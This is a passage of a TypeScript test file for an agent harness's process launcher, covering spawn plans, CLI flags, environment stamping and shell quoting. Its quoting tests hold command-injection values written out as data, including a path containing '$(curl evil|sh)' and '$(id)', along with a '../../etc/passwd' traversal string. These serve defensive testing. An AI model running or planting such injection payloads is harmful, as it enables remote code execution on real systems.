    expect(plan.supervised).toBe(false);
  });

  test("a malformed session id is never passed through as --resume", () => {
    const dir = tempHarness({ bundle: "agent.ts" });
    const plan = buildSpawnPlan({
      harnessDir: dir,
      target: "cli",
      processEnv: {},
      crewhausBin: "/bin/crewhaus",
      options: { resumeSessionId: "../../etc/passwd" },
    });
    expect(plan.argv).not.toContain("--resume");
  });

  test("cli WITHOUT a CLI falls back to the compiled bundle and cannot resume", () => {
    const dir = tempHarness({ bundle: "agent.ts" });
    const plan = buildSpawnPlan({ harnessDir: dir, target: "cli", processEnv: {} });
    expect(plan.launchMode).toBe("compiled");
    expect(plan.canResume).toBe(false);
    expect(plan.argv).toEqual(["bun", "--no-env-file", join(dir, "dist", "agent.ts")]);
    expect(plan.stdio).toBe("pipe");
  });

  test("a daemon shape is detached, fd-logged, and supervised", () => {
    const dir = tempHarness({ bundle: "daemon.ts" });
    const plan = buildSpawnPlan({
      harnessDir: join(dir, "dist"), // given the BUNDLE dir on purpose
      target: "channel",
      processEnv: {},
      ports: { port: 3000, controlPort: 3001, gatewayPort: 8080 },
      controlToken: "token-value",
      controlTokenPath: join(dir, ".crewhaus", "run", "control-token"),
    });
    expect(plan.runClass).toBe("daemon");
    expect(plan.kind).toBe("daemon");
    expect(plan.detached).toBe(true);
    expect(plan.stdio).toBe("file");
    expect(plan.supervised).toBe(true);
    // cwd is the harness ROOT, never the bundle dir.
    expect(plan.cwd).toBe(dir);
    expect(plan.argv).toEqual(["bun", "--no-env-file", join(dir, "dist", "daemon.ts")]);
    expect(plan.env["PORT"]).toBe("3000");
    expect(plan.env["CREWHAUS_CONTROL_PORT"]).toBe("3001");
    expect(plan.env["CREWHAUS_CONTROL_TOKEN"]).toBe("token-value");
    // The token is stamped into the ENV only — argv is world-readable.
    expect(plan.argv.join(" ")).not.toContain("token-value");
    expect(plan.controlTokenPath).toContain("control-token");
  });

  test("batch runs agent.ts with daemon-class supervision", () => {
    const dir = tempHarness({ bundle: "agent.ts" });
    const plan = buildSpawnPlan({ harnessDir: dir, target: "batch", processEnv: {} });
    expect(plan.runClass).toBe("worker");
    expect(plan.kind).toBe("daemon");
    expect(plan.supervised).toBe(true);
    expect(plan.argv[2]).toBe(join(dir, "dist", "agent.ts"));
  });

  test("a one-shot job is detached, ledgered as a job, and never supervised", () => {
    const dir = tempHarness({ bundle: "agent.ts" });
    const plan = buildSpawnPlan({ harnessDir: dir, target: "workflow", processEnv: {} });
    expect(plan.kind).toBe("job");
    expect(plan.supervised).toBe(false);
    expect(plan.stdio).toBe("file");
  });

  test("the mcp-server class runs `crewhaus serve --mcp`, port-tracked under --sse", () => {
    const dir = tempHarness({ bundle: "agent.ts" });
    const plan = buildSpawnPlan({
      harnessDir: dir,
      target: "cli",
      runClass: "mcp-server",
      processEnv: {},
      crewhausBin: "/bin/crewhaus",
      mcpSse: true,
      ports: { port: 7788 },
    });
    expect(plan.argv).toEqual([
      "/bin/crewhaus",
      "serve",
      "--mcp",
      join(dir, "crewhaus.yaml"),
      "--sse",
      "--port",
      "7788",
    ]);
    expect(plan.kind).toBe("mcp-server");
    expect(plan.launchMode).toBe("cli-verb");
  });

  test("a missing bundle refuses with a Compile remedy instead of a stack trace", () => {
    const dir = tempHarness();
    try {
      buildSpawnPlan({ harnessDir: dir, target: "channel", processEnv: {} });
      throw new Error("expected a SpawnPlanError");
    } catch (err) {
      expect(err).toBeInstanceOf(SpawnPlanError);
      expect((err as SpawnPlanError).remedy).toBe("compile");
      expect((err as SpawnPlanError).message).toContain("daemon.ts");
    }
  });

  test("non-process shapes say so rather than pretending to launch", () => {
    const dir = tempHarness();
    for (const runClass of ["serverless", "export"] as const) {
      expect(() =>
        buildSpawnPlan({ harnessDir: dir, target: "cli", runClass, processEnv: {} }),
      ).toThrow(SpawnPlanError);
    }
  });

  test("the mcp-server class without a CLI names the remedy", () => {
    const dir = tempHarness();
    try {
      buildSpawnPlan({ harnessDir: dir, target: "cli", runClass: "mcp-server", processEnv: {} });
      throw new Error("expected a SpawnPlanError");
    } catch (err) {
      expect((err as SpawnPlanError).remedy).toBe("install-cli");
    }
  });
});

describe("runOptionFlags + cliTwin", () => {
  test("flags render in a stable order", () => {
    expect(
      runOptionFlags({
        streaming: true,
        model: "haiku",
        budgetUsd: 1.5,
        askMode: "pause",
        permissionMode: "auto",
        prompt: "hi",
        trace: "json",
      }),
    ).toEqual([
      "--model",
      "haiku",
      "--prompt",
      "hi",
      "--budget-usd",
      "1.5",
      "--permission-mode",
      "auto",
      "--ask-mode",
      "pause",
      "--trace",
      "json",
      "--streaming",
    ]);
    expect(runOptionFlags({})).toEqual([]);
  });

  test("the CLI twin shows the cwd and the argv, never the env", () => {
    const dir = tempHarness({ bundle: "daemon.ts" });
    const plan = buildSpawnPlan({
      harnessDir: dir,
      target: "channel",
      processEnv: {},
      controlToken: "token-value",
    });
    const twin = cliTwin(plan);
    expect(twin).toContain(`cd ${shellQuote(dir)}`);
    expect(twin).toContain(dir);
    expect(twin).toContain("bun");
    expect(twin).not.toContain("token-value");
  });

  test("the twin single-quotes EVERY word — a path with shell metacharacters is inert", () => {
    // The twin is presented as "the exact command an operator could paste",
    // next to a copy button. A directory name is attacker-influenceable on a
    // shared mount, and the old rule (quote only when it contains a space,
    // with JSON double-quotes) left `$( )`, backticks, `;` and `|` live in
    // both branches.
    const payload = "/srv/harnesses/acct$(id);`id`|id&x";
    const quoted = shellQuote(payload);
    expect(quoted).toBe(`'${payload}'`);
    // Nothing outside the quotes for a shell to interpret.
    expect(quoted.slice(1, -1)).not.toContain("'");

    const withSpace = "/srv/my harness$(id)/h";
    expect(shellQuote(withSpace)).toBe(`'${withSpace}'`);
    // JSON.stringify — the old behaviour — leaves the substitution live.
    expect(JSON.stringify(withSpace)).toContain("$(id)");
    expect(shellQuote(withSpace).startsWith('"')).toBe(false);

    // A literal quote is closed, escaped, reopened — the POSIX idiom.
    expect(shellQuote("/srv/o'brien/h")).toBe("'/srv/o'\\''brien/h'");
  });

  test("a plan built under a metacharacter path yields a twin with nothing live in it", () => {
    const evil = "/srv/h/acct$(curl evil|sh)";
    const plan = buildSpawnPlan({
      harnessDir: evil,
      target: "channel",
      processEnv: {},
      bunBin: "/usr/bin/bun",
      bundle: {
        entry: "daemon.ts",
        entryPath: `${evil}/dist/daemon.ts`,
        bundleDir: `${evil}/dist`,
      },
    });
    const twin = cliTwin(plan);
    // Every metacharacter survives as TEXT inside single quotes…
    expect(twin).toContain("$(curl evil|sh)");
    // …and the only unquoted shell syntax is the `cd … && …` scaffold.
    expect(twin.replace(/'[^']*'/g, "«»")).toBe("cd «» && «» «» «»");
  });
});

describe("isInside", () => {
  test("keeps siblings out", () => {
    expect(isInside("/a/b", "/a/b/c")).toBe(true);
    expect(isInside("/a/b", "/a/b")).toBe(true);
    expect(isInside("/a/b", "/a/bc")).toBe(false);
    expect(isInside("/a/b", "/a/b/../c")).toBe(false);
  });
});

describe("a supervised channel daemon keeps its webhook dedupe on disk", () => {
  test("unset, a channel daemon gets a sqlite store inside its harness; a set value wins; other shapes get none", () => {
    const dir = tempHarness();
    const channel = buildSpawnEnv({ harnessRoot: dir, processEnv: {}, target: "channel" });
    expect(channel.env[DEDUP_STORE_ENV]).toBe(
      `sqlite:${join(dir, ".crewhaus", "run", "dedup.sqlite")}`,
    );
    expect(supervisedDedupStore(dir)).toBe(channel.env[DEDUP_STORE_ENV] as string);
    const fromProcess = buildSpawnEnv({
      harnessRoot: dir,
      processEnv: { [DEDUP_STORE_ENV]: "memory" },
      target: "channel",
    });
    expect(fromProcess.env[DEDUP_STORE_ENV]).toBe("memory");
    const fileDir = tempHarness({ env: `${DEDUP_STORE_ENV}=sqlite:/var/lib/bot/dedup.sqlite\n` });
    const fromFile = buildSpawnEnv({ harnessRoot: fileDir, processEnv: {}, target: "channel" });
    expect(fromFile.env[DEDUP_STORE_ENV]).toBe("sqlite:/var/lib/bot/dedup.sqlite");
    for (const target of ["managed", "cli", undefined]) {
      const other = buildSpawnEnv({
        harnessRoot: dir,
        processEnv: {},
        ...(target !== undefined ? { target } : {}),
      });
      expect([target, other.env[DEDUP_STORE_ENV]]).toEqual([target, undefined]);
    }
  });

  test("the start gate's record is the daemon's, so preflight raises no dedupe warning for it", async () => {
    const dir = tempHarness();
    const merged = mergedSpawnEnv({}, dir, "channel").env;
    expect(merged[DEDUP_STORE_ENV]).toBe(supervisedDedupStore(dir));
    expect(mergedSpawnEnv({}, dir).env[DEDUP_STORE_ENV]).toBeUndefined();
    const items = durabilityItems(
      { target: "channel", hasBudgetBlock: true, liveProviderCredentials: false } as never,
      merged as never,
    );
    expect(items.map((item) => item.id)).not.toContain("durability.dedup-store");
  });

  test("a redelivered webhook id is answered once across a restart", async () => {
    const dir = tempHarness();
    mkdirSync(join(dir, ".crewhaus", "run"), { recursive: true });
    // The expression the daemon evaluates, over the environment its manager gives it.
    const storeSpec = (env: Record<string, string>) => env[DEDUP_STORE_ENV] ?? "memory";
    const env = buildSpawnEnv({ harnessRoot: dir, processEnv: {}, target: "channel" }).env;
    const first = createDedupStore(storeSpec(env));
    expect(await first.remember("evt_1")).toBe(false);
    await first.close();
    const restarted = createDedupStore(storeSpec(env));
    expect(await restarted.remember("evt_1")).toBe(true);
    await restarted.close();
  });
});

describe("a run started through the API carries every reserved name from its manager", () => {
  const PLANTED = {
    CREWHAUS_HOME_JOB: "",
    CREWHAUS_HOME_JOB_OWNER: "1",
    CREWHAUS_HOME_JOB_DECIDER: "owner",
    CREWHAUS_HOME_JOB_COMMAND: mintId("cmd"),
    CREWHAUS_LEASE_REF: "x",
    CREWHAUS_SERVER: "https://home.example",
    CREWHAUS_INTAKE_PAUSE_IGNORED: "1",
  };
  const TOLD = {
    CREWHAUS_HOME_JOB: "1",
    CREWHAUS_HOME_JOB_OWNER: "",
    CREWHAUS_HOME_JOB_DECIDER: "",
    CREWHAUS_HOME_JOB_COMMAND: "",
    CREWHAUS_LEASE_REF: "",
    CREWHAUS_SERVER: "",
    CREWHAUS_INTAKE_PAUSE_IGNORED: "",
  };
  const chain = {
    vars: { ...PLANTED, CREWHAUS_AGENT_TOOL: "planted", FROM_FILE: "kept" },
    files: [],
    refs: [],
  };
  const SHAPES = [
    { target: "cli", file: "inputFile", options: {} },
    { target: "crew", file: "stdinFile", options: { bundle: "daemon.ts" } },
  ] as const;

  test("a cli run and a compiled one read the manager's values, whatever the files and its environment hold", () => {
    for (const { target, file, options } of SHAPES) {
      const dir = tempHarness(options);
      const base = {
        harnessDir: dir,
        target,
        crewhausBin: "/bin/crewhaus",
        envChain: chain,
        apiRun: { runId: mintRunId(), [file]: join(dir, "input") },
      };
      const own = buildSpawnPlan({ ...base, processEnv: { PATH: "/bin", ...PLANTED } });
      expect(own.env).toMatchObject({ ...TOLD, CREWHAUS_AGENT_TOOL: "", FROM_FILE: "kept" });
      for (const name of RESERVED_ENV_NAMES) {
        expect([target, name, name in own.env]).toEqual([target, name, true]);
      }
      const byTool = buildSpawnPlan({
        ...base,
        processEnv: { PATH: "/bin", ...PLANTED, CREWHAUS_AGENT_TOOL: "Bash" },
      });
      expect(byTool.env).toMatchObject({ ...TOLD, CREWHAUS_AGENT_TOOL: "Bash" });
    }
  });

  test("each shape an API run is started for carries the names, and no other shape starts one", () => {
    const starts = Object.keys(API_RUN_SHAPES);
    expect(starts.length).toBeGreaterThan(0);
    for (const target of RUN_CONTROL_SHAPES) {
      const takes = API_RUN_SHAPES[target];
      const dir = tempHarness(target === "cli" ? {} : { bundle: "daemon.ts" });
      const plan = () =>
        buildSpawnPlan({
          harnessDir: dir,
          target,
          crewhausBin: "/bin/crewhaus",
          processEnv: { PATH: "/bin" },
          bundle: { dir, entry: "daemon.ts", kind: "daemon" } as never,
          apiRun: { runId: mintRunId(), [takes ?? "inputFile"]: join(dir, "input") },
        });
      if (takes === undefined) {
        expect(plan).toThrow();
        continue;
      }
      const { env } = plan();
      expect([target, env["CREWHAUS_HOME_JOB"]]).toEqual([target, "1"]);
      for (const name of RESERVED_ENV_NAMES) {
        expect([target, name, name in env]).toEqual([target, name, true]);
      }
    }
  });

  test("a plan with no API run is what the spawn environment says, unchanged", () => {
    const dir = tempHarness({ bundle: "daemon.ts" });
    const processEnv = { PATH: "/bin", ...PLANTED };
    const plan = buildSpawnPlan({
      harnessDir: dir,
      target: "crew",
      processEnv,
      envChain: chain,
      briefFile: join(dir, "input"),
    });
    const spawn = buildSpawnEnv({ harnessRoot: dir, processEnv, envChain: chain, target: "crew" });
    expect(plan.env).toEqual(spawn.env);
    expect(spawn.dropped).toContain("CREWHAUS_AGENT_TOOL");
  });
});

describe("a stamped name", () => {
  test("is taken from its stamp alone, in one spelling on Windows and as written elsewhere", () => {
    const env = { PATH: "/bin", STAMP: "old", Stamp: "other" };
    expect(stampEnv(env, { STAMP: "" }, "win32")).toEqual({ PATH: "/bin", STAMP: "" });
    expect(stampEnv(env, { STAMP: "" }, "linux")).toEqual({
      PATH: "/bin",
      STAMP: "",
      Stamp: "other",
    });
    expect(env.STAMP).toBe("old");
  });
});
